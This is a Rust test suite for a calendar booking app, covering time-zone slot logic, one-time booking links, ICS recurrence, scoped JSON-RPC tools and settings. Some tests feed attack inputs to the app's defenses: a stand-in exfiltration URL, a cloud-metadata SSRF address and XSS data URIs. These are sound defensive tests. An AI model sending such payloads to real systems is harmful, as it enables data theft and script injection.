use chrono::{Duration, NaiveDate, TimeZone, Utc};
use rustcal::db::{BookingError, Database, NewBookingRequest};
use rustcal::ics::{generate_booking_ics, parse_busy_intervals};
use rustcal::mcp::{handle_jsonrpc, parse_scopes};
use rustcal::outbound::OutboundClient;
use rustcal::slots::{compute_slots_for_date, parse_tz};
use rustcal::AppState;
use serde_json::json;

#[test]
fn slot_engine_respects_timezone_buffer_daily_cap_and_evening_override() {
    let mut db = Database::open_in_memory().expect("in-memory db");
    let settings = db.get_settings().expect("settings");
    let rules = db.list_availability_rules().expect("rules");
    let host_tz = parse_tz("Europe/Berlin");
    let guest_tz = parse_tz("America/New_York");

    // Pick a future Thursday (2027-01-14 is Thursday)
    let date = NaiveDate::from_ymd_opt(2027, 1, 14).unwrap();
    let now = Utc.with_ymd_and_hms(2027, 1, 10, 12, 0, 0).unwrap();

    let standard_slots = compute_slots_for_date(
        date,
        host_tz,
        guest_tz,
        &rules,
        &[],
        &[],
        30,
        settings.buffer_minutes,
        settings.daily_cap,
        false,
        now,
        None,
    );
    assert!(!standard_slots.is_empty());
    assert!(standard_slots.iter().all(|s| !s.is_override));

    // Evening override unlocks 18:00-21:00 Berlin slots
    let override_slots = compute_slots_for_date(
        date,
        host_tz,
        guest_tz,
        &rules,
        &[],
        &[],
        30,
        settings.buffer_minutes,
        settings.daily_cap,
        true,
        now,
        None,
    );
    assert!(override_slots.len() > standard_slots.len());
    assert!(override_slots.iter().any(|s| s.is_override && s.host_label == "19:00"));

    // Confirm timezone offset conversion (Berlin UTC+1 vs New York UTC-5 in January = 6h diff)
    let fourteen_berlin = override_slots
        .iter()
        .find(|s| s.host_label == "14:00")
        .expect("14:00 Berlin slot");
    assert_eq!(fourteen_berlin.guest_label, "08:00");

    // Book that slot and verify buffer removes adjacent slot
    let booking = db
        .create_booking_atomic(
            NewBookingRequest {
                meeting_slug: "30m".to_string(),
                guest_name: "Dmitry".to_string(),
                guest_email: "dmitry@example.com".to_string(),
                guest_timezone: "America/New_York".to_string(),
                topic: "Sync".to_string(),
                start_utc: fourteen_berlin.start_utc,
                end_utc: fourteen_berlin.end_utc,
                video_url: "https://meet.jit.si/test".to_string(),
                sync_adapter: "ics_jitsi".to_string(),
                google_event_id: None,
                burn_link_token: None,
            },
            10,
            4,
        )
        .expect("booking created");

    let after_booking = compute_slots_for_date(
        date,
        host_tz,
        guest_tz,
        &rules,
        &[booking],
        &[],
        30,
        10,
        4,
        false,
        now,
        None,
    );
    assert!(!after_booking.iter().any(|s| s.host_label == "14:00"));
    assert!(!after_booking.iter().any(|s| s.host_label == "13:30"));
    assert!(!after_booking.iter().any(|s| s.host_label == "14:30"));

    // Daily cap = 1 should block all slots on that day
    let capped = compute_slots_for_date(
        date,
        host_tz,
        guest_tz,
        &rules,
        &db.list_bookings(false, 10).unwrap(),
        &[],
        30,
        10,
        1,
        false,
        now,
        None,
    );
    assert!(capped.is_empty());
}

#[test]
fn burn_link_redeems_once_and_prevents_double_booking() {
    let mut db = Database::open_in_memory().expect("db");
    let link = db
        .create_burn_link("30m", "Dmitry", true)
        .expect("burn link");
    assert_eq!(link.status, "waiting");

    let start = Utc.with_ymd_and_hms(2027, 1, 14, 13, 0, 0).unwrap();
    let end = start + Duration::minutes(30);

    let first = db
        .create_booking_atomic(
            NewBookingRequest {
                meeting_slug: "30m".to_string(),
                guest_name: "Dmitry".to_string(),
                guest_email: "dmitry@example.com".to_string(),
                guest_timezone: "Europe/Berlin".to_string(),
                topic: "Architecture".to_string(),
                start_utc: start,
                end_utc: end,
                video_url: "https://meet.jit.si/rc-1".to_string(),
                sync_adapter: "ics_jitsi".to_string(),
                google_event_id: None,
                burn_link_token: Some(link.token.clone()),
            },
            10,
            4,
        )
        .expect("first booking succeeds");

    // Burn link must now be burned
    let refreshed = db.get_burn_link_by_token(&link.token).unwrap().unwrap();
    assert_eq!(refreshed.status, "burned");
    assert_eq!(refreshed.booking_id, Some(first.id));

    // Second attempt using same burn link fails with BurnLinkAlreadyUsed returning manage_token
    let second_burn = db.create_booking_atomic(
        NewBookingRequest {
            meeting_slug: "30m".to_string(),
            guest_name: "Attacker".to_string(),
            guest_email: "other@example.com".to_string(),
            guest_timezone: "Europe/Berlin".to_string(),
            topic: String::new(),
            start_utc: start + Duration::hours(2),
            end_utc: end + Duration::hours(2),
            video_url: "https://meet.jit.si/rc-2".to_string(),
            sync_adapter: "ics_jitsi".to_string(),
            google_event_id: None,
            burn_link_token: Some(link.token.clone()),
        },
        10,
        4,
    );
    match second_burn {
        Err(BookingError::BurnLinkAlreadyUsed(tok)) => assert_eq!(tok, first.manage_token),
        other => panic!("expected BurnLinkAlreadyUsed, got {other:?}"),
    }

    // Double booking overlapping same time without burn link must also fail
    let overlap = db.create_booking_atomic(
        NewBookingRequest {
            meeting_slug: "30m".to_string(),
            guest_name: "Someone".to_string(),
            guest_email: "someone@example.com".to_string(),
            guest_timezone: "Europe/Berlin".to_string(),
            topic: String::new(),
            start_utc: start + Duration::minutes(15),
            end_utc: end + Duration::minutes(15),
            video_url: "https://meet.jit.si/rc-3".to_string(),
            sync_adapter: "ics_jitsi".to_string(),
            google_event_id: None,
            burn_link_token: None,
        },
        10,
        4,
    );
    assert!(matches!(overlap, Err(BookingError::SlotUnavailable(_))));
}

#[test]
fn hybrid_mode_switch_preserves_all_bookings_and_rules() {
    let mut db = Database::open_in_memory().expect("db");
    let start = Utc.with_ymd_and_hms(2027, 2, 10, 10, 0, 0).unwrap();
    let booking = db
        .create_booking_atomic(
            NewBookingRequest {
                meeting_slug: "30m".to_string(),
                guest_name: "Elena".to_string(),
                guest_email: "elena@example.com".to_string(),
                guest_timezone: "UTC".to_string(),
                topic: "Hybrid test".to_string(),
                start_utc: start,
                end_utc: start + Duration::minutes(30),
                video_url: "https://meet.jit.si/elena".to_string(),
                sync_adapter: "ics_jitsi".to_string(),
                google_event_id: None,
                burn_link_token: None,
            },
            10,
            4,
        )
        .expect("booking");

    db.set_calendar_mode("advanced").expect("switch to advanced");
    assert_eq!(db.get_settings().unwrap().calendar_mode, "advanced");
    assert_eq!(db.list_bookings(false, 10).unwrap().len(), 1);
    assert_eq!(db.list_unsynced_upcoming_bookings().unwrap().len(), 1);

    db.set_calendar_mode("simple").expect("switch back to simple");
    assert_eq!(db.get_settings().unwrap().calendar_mode, "simple");
    let still_there = db.get_booking_by_id(booking.id).unwrap().unwrap();
    assert_eq!(still_there.reference, booking.reference);
    assert_eq!(db.list_availability_rules().unwrap().len(), 7);
}

#[test]
fn ics_generate_and_parse_round_trip() {
    let mut db = Database::open_in_memory().expect("db");
    let settings = db.get_settings().unwrap();
    let meeting = db.get_meeting_type_by_slug("30m").unwrap().unwrap();
    let start = Utc.with_ymd_and_hms(2027, 3, 4, 15, 0, 0).unwrap();
    let end = start + Duration::minutes(30);
    let booking = db
        .create_booking_atomic(
            NewBookingRequest {
                meeting_slug: "30m".to_string(),
                guest_name: "Sora".to_string(),
                guest_email: "sora@example.com".to_string(),
                guest_timezone: "UTC".to_string(),
                topic: "ICS test".to_string(),
                start_utc: start,
                end_utc: end,
                video_url: "https://meet.google.com/abc-defg-hij".to_string(),
                sync_adapter: "google_oauth".to_string(),
                google_event_id: None,
                burn_link_token: None,
            },
            10,
            4,
        )
        .unwrap();

    let ics = generate_booking_ics(&booking, &meeting, &settings, false);
    assert!(ics.contains("BEGIN:VCALENDAR"));
    assert!(ics.contains("METHOD:REQUEST"));
    assert!(ics.contains("DTSTART:20270304T150000Z"));

    let intervals = parse_busy_intervals(&ics, parse_tz("UTC"));
    assert_eq!(intervals.len(), 1);
    assert_eq!(intervals[0].0, start);
    assert_eq!(intervals[0].1, end);
}

#[test]
fn mcp_jsonrpc_tools_and_scope_enforcement() {
    let db = Database::open_in_memory().expect("db");
    let state = AppState::new(db);

    let full_scopes = parse_scopes("read:slots,read:bookings,write:burn_links,write:bookings");
    let read_only = parse_scopes("read:slots");

    // 1. initialize
    let init = handle_jsonrpc(
        &state,
        &json!({ "jsonrpc": "2.0", "id": 1, "method": "initialize" }),
        &full_scopes,
    )
    .unwrap();
    assert_eq!(init["result"]["serverInfo"]["name"], "rustcal");

    // 2. tools/list
    let tools = handle_jsonrpc(
        &state,
        &json!({ "jsonrpc": "2.0", "id": 2, "method": "tools/list" }),
        &full_scopes,
    )
    .unwrap();
    assert_eq!(tools["result"]["tools"].as_array().unwrap().len(), 6);

    // 3. Scope enforcement: read-only token denied create_burn_link
    let denied = handle_jsonrpc(
        &state,
        &json!({
            "jsonrpc": "2.0",
            "id": 3,
            "method": "tools/call",
            "params": {
                "name": "create_burn_link",
                "arguments": { "guest_name": "Dmitry", "evening_override": true }
            }
        }),
        &read_only,
    )
    .unwrap();
    assert_eq!(denied["error"]["code"], -32003);

    // 4. Full scope creates burn link and blocks focus time
    let created = handle_jsonrpc(
        &state,
        &json!({
            "jsonrpc": "2.0",
            "id": 4,
            "method": "tools/call",
            "params": {
                "name": "create_burn_link",
                "arguments": { "guest_name": "Dmitry", "evening_override": true }
            }
        }),
        &full_scopes,
    )
    .unwrap();
    let payload_text = created["result"]["content"][0]["text"].as_str().unwrap();
    assert!(payload_text.contains("Dmitry"));
    assert!(payload_text.contains("?t="));

    let blocked = handle_jsonrpc(
        &state,
        &json!({
            "jsonrpc": "2.0",
            "id": 5,
            "method": "tools/call",
            "params": {
                "name": "block_focus_time",
                "arguments": {
                    "start_rfc3339": "2027-04-01T09:00:00Z",
                    "end_rfc3339": "2027-04-01T11:00:00Z",
                    "title": "Compiler work"
                }
            }
        }),
        &full_scopes,
    )
    .unwrap();
    assert_eq!(blocked["result"]["isError"], false);
}

#[test]
fn outbound_allowlist_blocks_unknown_and_ssrf_hosts_and_logs_audit() {
    let db = Database::open_in_memory().expect("db");
    let settings = db.get_settings().unwrap();
    let client = OutboundClient::new();

    // Unlisted external host must be denied
    let denied_ext = client.check_url_allowed(
        "https://evil.example.org/exfil",
        &settings,
        Some(&db),
        "test_exfil",
    );
    assert!(denied_ext.is_err());

    // Localhost / SSRF IP must be denied
    let denied_ssrf = client.check_url_allowed(
        "https://169.254.169.254/latest/meta-data",
        &settings,
        Some(&db),
        "test_ssrf",
    );
    assert!(denied_ssrf.is_err());

    // Allowed host passes
    let allowed = client.check_url_allowed(
        "https://api.resend.com/emails",
        &settings,
        Some(&db),
        "resend_email",
    );
    assert!(allowed.is_ok());

    assert_eq!(db.count_denied_outbound().unwrap(), 2);
}

#[test]
fn notification_recipients_include_both_guest_and_owner_with_google_fallback() {
    let db = Database::open_in_memory().expect("db");
    db.ensure_host_identity(Some("Alexey"), Some("alexey@example.com"))
        .unwrap();
    let settings = db.get_settings().unwrap();
    let both = rustcal::providers::resolve_notification_recipients(&settings, "dmitry@example.com");
    assert_eq!(both, vec!["dmitry@example.com", "alexey@example.com"]);

    // Fallback to google_account_email when host_email is empty
    let mut fallback_settings = settings;
    fallback_settings.host_email.clear();
    fallback_settings.google_account_email = "alexey.oauth@gmail.com".to_string();
    let fallback = rustcal::providers::resolve_notification_recipients(
        &fallback_settings,
        "dmitry@example.com",
    );
    assert_eq!(
        fallback,
        vec!["dmitry@example.com", "alexey.oauth@gmail.com"]
    );

    assert_eq!(
        rustcal::providers::ics_mime_type(false),
        "text/calendar; method=REQUEST; charset=utf-8"
    );
    assert_eq!(
        rustcal::providers::ics_mime_type(true),
        "text/calendar; method=CANCEL; charset=utf-8"
    );
}

#[test]
fn meeting_types_crud_validation_and_mcp_upsert() {
    let db = Database::open_in_memory().expect("db");

    // Reserved slug rejected
    assert!(db
        .upsert_meeting_type("admin", "Bad", 30, "", "")
        .is_err());

    // Create 15m and 60m meeting types
    let mt15 = db
        .upsert_meeting_type("/15m", "Quick Intro", 15, "Auto-Jitsi", "Fast chat")
        .expect("15m created");
    assert_eq!(mt15.slug, "15m");
    assert_eq!(mt15.duration_minutes, 15);

    // Update existing 15m by slug
    let mt15_updated = db
        .upsert_meeting_type("15m", "Quick Intro v2", 20, "Google Meet", "Updated")
        .expect("15m updated");
    assert_eq!(mt15_updated.title, "Quick Intro v2");
    assert_eq!(mt15_updated.duration_minutes, 20);

    // Can pause/delete when another active type exists
    db.toggle_meeting_type(mt15_updated.id).expect("pause 15m");
    assert_eq!(db.list_meeting_types().unwrap().len(), 1);
    assert_eq!(db.list_all_meeting_types().unwrap().len(), 2);

    // Cannot pause or delete the last remaining active type (30m)
    let only_active = db.list_meeting_types().unwrap()[0].id;
    assert!(db.toggle_meeting_type(only_active).is_err());
    assert!(db.delete_meeting_type(only_active).is_err());

    // Upsert via MCP JSON-RPC
    let state = AppState::new(db);
    let scopes = parse_scopes("write:bookings");
    let res = handle_jsonrpc(
        &state,
        &json!({
            "jsonrpc": "2.0",
            "id": 9,
            "method": "tools/call",
            "params": {
                "name": "upsert_meeting_type",
                "arguments": {
                    "slug": "deep-dive",
                    "title": "60m Architecture Deep Dive",
                    "duration_minutes": 60
                }
            }
        }),
        &scopes,
    )
    .unwrap();
    let text = res["result"]["content"][0]["text"].as_str().unwrap();
    assert!(text.contains("/deep-dive"));
}

#[test]
fn inline_edit_meeting_type_renames_slug_in_place_and_migrates_links() {
    let mut db = Database::open_in_memory().expect("db");
    let mt60 = db
        .upsert_meeting_type("60", "Meeting with Alexey", 60, "Google Meet", "1hr meeting")
        .expect("create /60");
    let link = db
        .create_burn_link("60", "Dmitry", false)
        .expect("burn link on /60");

    // Cannot rename to an existing slug ('30m')
    assert!(db
        .update_meeting_type_by_id(mt60.id, "30m", "Collision", 60, "", "")
        .is_err());

    // Rename /60 -> /60m in place (no duplicate row)
    let renamed = db
        .update_meeting_type_by_id(
            mt60.id,
            "60m",
            "Meeting with Alexey",
            60,
            "Google Meet / Auto-Jitsi",
            "1hr deep-dive session",
        )
        .expect("rename /60 to /60m");
    assert_eq!(renamed.id, mt60.id);
    assert_eq!(renamed.slug, "60m");
    assert_eq!(db.list_all_meeting_types().unwrap().len(), 2);

    // Existing burn link was migrated to /60m
    let migrated_link = db.get_burn_link_by_token(&link.token).unwrap().unwrap();
    assert_eq!(migrated_link.meeting_slug, "60m");
}

#[test]
fn google_freebusy_blocks_overlapping_60m_slots_on_jan_04() {
    let mut db = Database::open_in_memory().expect("db");
    db.set_calendar_mode("advanced").expect("advanced mode");
    let settings = db.get_settings().expect("settings");
    let rules = db.list_availability_rules().expect("rules");

    // 10:30–12:30 Europe/Belgrade (UTC+1 in January) = 09:30–11:30 UTC
    let freebusy_json = r#"{
        "kind": "calendar#freeBusy",
        "timeMin": "2027-01-01T00:00:00Z",
        "timeMax": "2027-03-01T00:00:00Z",
        "calendars": {
            "primary": {
                "busy": [
                    {
                        "start": "2027-01-04T09:30:00Z",
                        "end": "2027-01-04T11:30:00Z"
                    }
                ]
            }
        }
    }"#;

    let intervals = rustcal::providers::parse_google_freebusy_response(freebusy_json)
        .expect("parse valid freeBusy response");
    assert_eq!(intervals.len(), 1);

    db.replace_google_cache(&intervals)
        .expect("replace google cache");
    assert_eq!(db.count_google_cached_blocks().unwrap(), 1);

    let now = Utc.with_ymd_and_hms(2027, 1, 1, 12, 0, 0).unwrap();
    let busy_blocks = db
        .list_busy_blocks_in_range(now - Duration::days(1), now + Duration::days(30))
        .expect("list busy blocks");
    assert_eq!(busy_blocks.len(), 1);

    let tz = parse_tz("Europe/Belgrade");
    let jan_04 = NaiveDate::from_ymd_opt(2027, 1, 4).unwrap();
    let slots = compute_slots_for_date(
        jan_04,
        tz,
        tz,
        &rules,
        &[],
        &busy_blocks,
        60,
        settings.buffer_minutes,
        settings.daily_cap,
        false,
        now,
        None,
    );

    let labels: Vec<&str> = slots.iter().map(|s| s.guest_label.as_str()).collect();
    // 09:30–10:30 ends right when busy starts at 10:30, and 12:30–13:30 starts right when busy ends
    assert!(labels.contains(&"09:30"), "09:30 should stay available: {labels:?}");
    assert!(labels.contains(&"12:30"), "12:30 should stay available: {labels:?}");
    for blocked in ["10:00", "10:30", "11:00", "11:30", "12:00"] {
        assert!(
            !labels.contains(&blocked),
            "{blocked} must be blocked by 10:30-12:30 Google event: {labels:?}"
        );
    }

    // Atomic booking inside busy window must also be rejected in advanced mode
    let conflict = db.create_booking_atomic(
        NewBookingRequest {
            meeting_slug: "60".to_string(),
            guest_name: "Guest".to_string(),
            guest_email: "guest@example.com".to_string(),
            guest_timezone: "Europe/Belgrade".to_string(),
            topic: String::new(),
            start_utc: Utc.with_ymd_and_hms(2027, 1, 4, 10, 0, 0).unwrap(),
            end_utc: Utc.with_ymd_and_hms(2027, 1, 4, 11, 0, 0).unwrap(),
            video_url: "https://meet.jit.si/test".to_string(),
            sync_adapter: "google_oauth".to_string(),
            google_event_id: None,
            burn_link_token: None,
        },
        settings.buffer_minutes,
        settings.daily_cap,
    );
    assert!(matches!(conflict, Err(BookingError::SlotUnavailable(_))));

    // Switching back to simple mode must ignore stale google_cache blocks
    db.set_calendar_mode("simple").expect("simple mode");
    let simple_blocks = db
        .list_busy_blocks_in_range(now - Duration::days(1), now + Duration::days(30))
        .expect("simple mode blocks");
    assert!(simple_blocks.is_empty());

    // Error response inside calendars.primary.errors must return Err
    let err_json = r#"{
        "calendars": {
            "primary": {
                "errors": [{ "domain": "global", "reason": "notFound" }],
                "busy": []
            }
        }
    }"#;
    assert!(rustcal::providers::parse_google_freebusy_response(err_json).is_err());
}

#[test]
fn ics_rrule_expands_weekly_dst_exdate_recurrence_id_and_monthly_byday() {
    let ics = "\
BEGIN:VCALENDAR\r\n\
VERSION:2.0\r\n\
PRODID:-//Google Inc//Google Calendar 70.9054//EN\r\n\
BEGIN:VEVENT\r\n\
UID:weekly-sync@google.com\r\n\
DTSTART;TZID=Europe/Belgrade:20261020T093000\r\n\
DTEND;TZID=Europe/Belgrade:20261020T103000\r\n\
RRULE:FREQ=WEEKLY;BYDAY=TU\r\n\
EXDATE;TZID=Europe/Belgrade:20270112T093000\r\n\
SUMMARY:Weekly Sync\r\n\
END:VEVENT\r\n\
BEGIN:VEVENT\r\n\
UID:weekly-sync@google.com\r\n\
RECURRENCE-ID;TZID=Europe/Belgrade:20270119T093000\r\n\
DTSTART;TZID=Europe/Belgrade:20270119T150000\r\n\
DTEND;TZID=Europe/Belgrade:20270119T160000\r\n\
STATUS:CONFIRMED\r\n\
SUMMARY:Weekly Sync (Moved)\r\n\
END:VEVENT\r\n\
BEGIN:VEVENT\r\n\
UID:weekly-sync@google.com\r\n\
RECURRENCE-ID;TZID=Europe/Belgrade:20270126T093000\r\n\
DTSTART;TZID=Europe/Belgrade:20270126T093000\r\n\
DTEND;TZID=Europe/Belgrade:20270126T103000\r\n\
STATUS:CANCELLED\r\n\
SUMMARY:Weekly Sync (Cancelled)\r\n\
END:VEVENT\r\n\
BEGIN:VEVENT\r\n\
UID:monthly-review@google.com\r\n\
DTSTART;TZID=Europe/Belgrade:20270129T140000\r\n\
DURATION:PT1H\r\n\
RRULE:FREQ=MONTHLY;BYDAY=-1FR;COUNT=2\r\n\
SUMMARY:Monthly Review\r\n\
END:VEVENT\r\n\
END:VCALENDAR\r\n";

    let intervals = rustcal::ics::parse_busy_intervals_window(
        ics,
        parse_tz("Europe/Belgrade"),
        Utc.with_ymd_and_hms(2027, 1, 1, 0, 0, 0).unwrap(),
        Utc.with_ymd_and_hms(2027, 4, 5, 0, 0, 0).unwrap(),
    );

    // 1. DST wall-clock preservation: 09:30 Belgrade in winter (CET, UTC+1) = 08:30Z..09:30Z
    let jan_05 = (
        Utc.with_ymd_and_hms(2027, 1, 5, 8, 30, 0).unwrap(),
        Utc.with_ymd_and_hms(2027, 1, 5, 9, 30, 0).unwrap(),
    );
    assert!(
        intervals.contains(&jan_05),
        "Expected 2027-01-05 08:30Z..09:30Z in {intervals:?}"
    );
    // Must not drift to summer UTC+2 (07:30Z)
    let jan_05_drifted = (
        Utc.with_ymd_and_hms(2027, 1, 5, 7, 30, 0).unwrap(),
        Utc.with_ymd_and_hms(2027, 1, 5, 8, 30, 0).unwrap(),
    );
    assert!(!intervals.contains(&jan_05_drifted));

    // 2. EXDATE excludes 2027-01-12
    let jan_12_start = Utc.with_ymd_and_hms(2027, 1, 12, 8, 30, 0).unwrap();
    assert!(!intervals.iter().any(|(s, _)| *s == jan_12_start));

    // 3. RECURRENCE-ID moves 2027-01-19 from 09:30 (08:30Z) to 15:00 (14:00Z..15:00Z)
    let jan_19_old = Utc.with_ymd_and_hms(2027, 1, 19, 8, 30, 0).unwrap();
    let jan_19_moved = (
        Utc.with_ymd_and_hms(2027, 1, 19, 14, 0, 0).unwrap(),
        Utc.with_ymd_and_hms(2027, 1, 19, 15, 0, 0).unwrap(),
    );
    assert!(!intervals.iter().any(|(s, _)| *s == jan_19_old));
    assert!(intervals.contains(&jan_19_moved));

    // 4. RECURRENCE-ID with STATUS:CANCELLED frees 2027-01-26
    let jan_26_start = Utc.with_ymd_and_hms(2027, 1, 26, 8, 30, 0).unwrap();
    assert!(!intervals.iter().any(|(s, _)| *s == jan_26_start));

    // 5. Monthly BYDAY=-1FR with DURATION:PT1H and COUNT=2 emits Jan 29 and Feb 26 only
    let jan_29 = (
        Utc.with_ymd_and_hms(2027, 1, 29, 13, 0, 0).unwrap(),
        Utc.with_ymd_and_hms(2027, 1, 29, 14, 0, 0).unwrap(),
    );
    let feb_26 = (
        Utc.with_ymd_and_hms(2027, 2, 26, 13, 0, 0).unwrap(),
        Utc.with_ymd_and_hms(2027, 2, 26, 14, 0, 0).unwrap(),
    );
    let mar_26_start = Utc.with_ymd_and_hms(2027, 3, 26, 13, 0, 0).unwrap();
    assert!(intervals.contains(&jan_29));
    assert!(intervals.contains(&feb_26));
    assert!(!intervals.iter().any(|(s, _)| *s == mar_26_start));
}

#[test]
fn calendars_option_c_preferences_timezone_and_focus_overrides() {
    let mut db = Database::open_in_memory().expect("db");

    // 1. Update host timezone together with weekly availability
    let rules = db.list_availability_rules().expect("rules");
    db.update_availability_and_tz(&rules, 15, 6, Some("Europe/Belgrade"))
        .expect("update availability and tz");
    let s = db.get_settings().expect("settings");
    assert_eq!(s.host_timezone, "Europe/Belgrade");
    assert_eq!(s.buffer_minutes, 15);
    assert_eq!(s.daily_cap, 6);

    // 2. Video preference overrides (Auto Google Meet <-> Jitsi <-> Static URL)
    db.update_video_preference("jitsi", "").expect("jitsi override");
    let s = db.get_settings().unwrap();
    assert!(!s.google_auto_meet);
    assert_eq!(s.simple_video_mode, "jitsi");

    db.update_video_preference("static", "https://zoom.us/j/123456")
        .expect("static override");
    let s = db.get_settings().unwrap();
    assert!(!s.google_auto_meet);
    assert_eq!(s.simple_video_mode, "static");
    assert_eq!(s.static_video_url, "https://zoom.us/j/123456");

    db.update_video_preference("google_meet", "")
        .expect("back to google meet");
    assert!(db.get_settings().unwrap().google_auto_meet);

    // 3. Date Overrides (focus busy blocks) CRUD
    let start = Utc.with_ymd_and_hms(2027, 5, 10, 11, 0, 0).unwrap();
    let end = Utc.with_ymd_and_hms(2027, 5, 10, 15, 0, 0).unwrap();
    let block = db
        .add_busy_block("focus", "Flight to Belgrade", start, end)
        .expect("add focus override");
    let list = db
        .list_focus_blocks(Utc.with_ymd_and_hms(2027, 5, 1, 0, 0, 0).unwrap())
        .expect("list focus blocks");
    assert_eq!(list.len(), 1);
    assert_eq!(list[0].id, block.id);
    assert_eq!(list[0].title, "Flight to Belgrade");

    db.delete_focus_block(block.id).expect("delete focus block");
    let after = db
        .list_focus_blocks(Utc.with_ymd_and_hms(2027, 5, 1, 0, 0, 0).unwrap())
        .expect("list after delete");
    assert!(after.is_empty());
}

#[test]
fn appearance_themes_colors_logo_validation_and_reset() {
    let db = Database::open_in_memory().expect("db");

    // Defaults
    let initial = db.get_settings().expect("settings");
    assert_eq!(initial.layout_theme, "editorial");
    assert_eq!(initial.accent_color, "#903F00");
    assert_eq!(initial.surface_tone, "warm");
    assert_eq!(initial.corner_style, "rounded");
    assert!(!initial.hide_powered_by);
    assert!(initial.monogram_fallback);

    // Valid SVG base64 logo + Minimal Centered theme + custom color
    let valid_svg_uri = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjwvc3ZnPg==";
    db.update_appearance(
        "centered",
        "Alexey Studio",
        "#0f766e",
        "slate",
        "pill",
        true,
        true,
        valid_svg_uri,
        "studio-mark.svg · 0.1 KB",
        false,
    )
    .expect("save appearance");

    let saved = db.get_settings().expect("saved settings");
    assert_eq!(saved.layout_theme, "centered");
    assert_eq!(saved.brand_name, "Alexey Studio");
    assert_eq!(saved.accent_color, "#0F766E");
    assert_eq!(saved.surface_tone, "slate");
    assert_eq!(saved.corner_style, "pill");
    assert!(saved.hide_powered_by);
    assert_eq!(saved.logo_data_uri, valid_svg_uri);
    assert_eq!(
        rustcal::db::compute_monogram(&saved.brand_name, &saved.host_name),
        "AS"
    );

    // Generated CSS theme block includes custom hex and pill radii
    let css = rustcal::web::build_guest_theme_css(&saved);
    assert!(css.contains("--primary:#0F766E;"));
    assert!(css.contains("--btn-radius:9999px;"));

    // Updating without a new logo preserves existing logo
    db.update_appearance(
        "sidebar",
        "Alexey Studio",
        "#3730A3",
        "carbon",
        "sharp",
        false,
        true,
        "",
        "",
        false,
    )
    .expect("switch to sidebar preserving logo");
    let sidebar = db.get_settings().unwrap();
    assert_eq!(sidebar.layout_theme, "sidebar");
    assert_eq!(sidebar.logo_data_uri, valid_svg_uri);
    assert_eq!(sidebar.surface_tone, "carbon");

    // Rejects malicious / invalid data URIs (XSS / HTML / javascript) and enforces 5 MB limit
    assert!(rustcal::db::validate_logo_data_uri("javascript:alert(1)").is_err());
    assert!(rustcal::db::validate_logo_data_uri("data:text/html;base64,PHNjcmlwdD4=").is_err());
    assert!(rustcal::db::validate_logo_data_uri("data:image/svg+xml,<svg onload=alert(1)>").is_err());
    let large_logo_b64 = format!("data:image/webp;base64,{}", "A".repeat(4_000_000));
    assert!(rustcal::db::validate_logo_data_uri(&large_logo_b64).is_ok());
    let oversized_logo_b64 = format!("data:image/webp;base64,{}", "A".repeat(7_300_000));
    assert!(rustcal::db::validate_logo_data_uri(&oversized_logo_b64).is_err());

    // Reset restores Editorial Split defaults and clears logo
    db.reset_appearance().expect("reset appearance");
    let reset = db.get_settings().unwrap();
    assert_eq!(reset.layout_theme, "editorial");
    assert_eq!(reset.accent_color, "#903F00");
    assert!(reset.logo_data_uri.is_empty());
}

#[test]
fn multi_calendar_five_limit_conflict_blocking_toggle_and_write_target() {
    let mut db = Database::open_in_memory().expect("db");

    // Add 2 Google OAuth accounts + 3 iCal feeds = 5 total
    let g1 = db
        .add_or_update_google_source("Personal Google", "alex@gmail.com", "primary", "tok-g1")
        .expect("g1");
    assert!(g1.is_write_target);

    let g2 = db
        .add_or_update_google_source("Work Google", "alex@company.dev", "primary", "tok-g2")
        .expect("g2");
    assert!(!g2.is_write_target);

    let ic1 = db
        .add_ics_source("Apple iCloud", "https://p42-caldav.icloud.com/published/2/personal.ics")
        .expect("ic1");
    let ic2 = db
        .add_ics_source("Outlook 365", "https://outlook.office365.com/owa/calendar/work.ics")
        .expect("ic2");
    let ic3 = db
        .add_ics_source("Proton", "https://calendar.proton.me/api/calendar/v1/url/family.ics")
        .expect("ic3");
    assert_eq!(db.list_calendar_sources().unwrap().len(), 5);

    // 6th calendar (Google or ICS) must be rejected
    assert!(db
        .add_or_update_google_source("Extra", "extra@gmail.com", "primary", "tok-g3")
        .is_err());
    assert!(db
        .add_ics_source("Extra ICS", "https://calendar.example.org/extra.ics")
        .is_err());

    // Private / non-HTTPS ICS URLs must be rejected
    assert!(db
        .add_ics_source("Bad HTTP", "http://calendar.example.org/feed.ics")
        .is_err());
    assert!(db
        .add_ics_source("SSRF", "https://127.0.0.1/feed.ics")
        .is_err());

    // Dynamic OutboundClient allowlist permits all 3 connected .ics hosts and denies unlisted
    let settings = db.get_settings().unwrap();
    let client = OutboundClient::new();
    assert!(client
        .check_url_allowed(
            "https://p42-caldav.icloud.com/published/2/personal.ics",
            &settings,
            None,
            "ics_busy_sync"
        )
        .is_ok());
    assert!(client
        .check_url_allowed(
            "https://outlook.office365.com/owa/calendar/work.ics",
            &settings,
            None,
            "ics_busy_sync"
        )
        .is_ok());
    assert!(client
        .check_url_allowed(
            "https://calendar.proton.me/api/calendar/v1/url/family.ics",
            &settings,
            None,
            "ics_busy_sync"
        )
        .is_ok());
    assert!(client
        .check_url_allowed("https://evil.example.org/feed.ics", &settings, None, "ics_busy_sync")
        .is_err());

    // Populate distinct busy intervals across G1, G2, and iCloud (ic1) on 2027-01-14 (Thu, Europe/Berlin UTC+1)
    db.replace_calendar_source_cache(
        g1.id,
        &[(
            Utc.with_ymd_and_hms(2027, 1, 14, 9, 0, 0).unwrap(),  // 10:00-11:00 Berlin
            Utc.with_ymd_and_hms(2027, 1, 14, 10, 0, 0).unwrap(),
        )],
    )
    .unwrap();
    db.replace_calendar_source_cache(
        g2.id,
        &[(
            Utc.with_ymd_and_hms(2027, 1, 14, 11, 0, 0).unwrap(), // 12:00-13:00 Berlin
            Utc.with_ymd_and_hms(2027, 1, 14, 12, 0, 0).unwrap(),
        )],
    )
    .unwrap();
    db.replace_calendar_source_cache(
        ic1.id,
        &[(
            Utc.with_ymd_and_hms(2027, 1, 14, 14, 0, 0).unwrap(), // 15:00-16:00 Berlin
            Utc.with_ymd_and_hms(2027, 1, 14, 15, 0, 0).unwrap(),
        )],
    )
    .unwrap();
    let _ = (ic2.id, ic3.id);

    let now = Utc.with_ymd_and_hms(2027, 1, 10, 12, 0, 0).unwrap();
    let blocks = db
        .list_busy_blocks_in_range(now, now + Duration::days(10))
        .unwrap();
    assert_eq!(blocks.len(), 3);

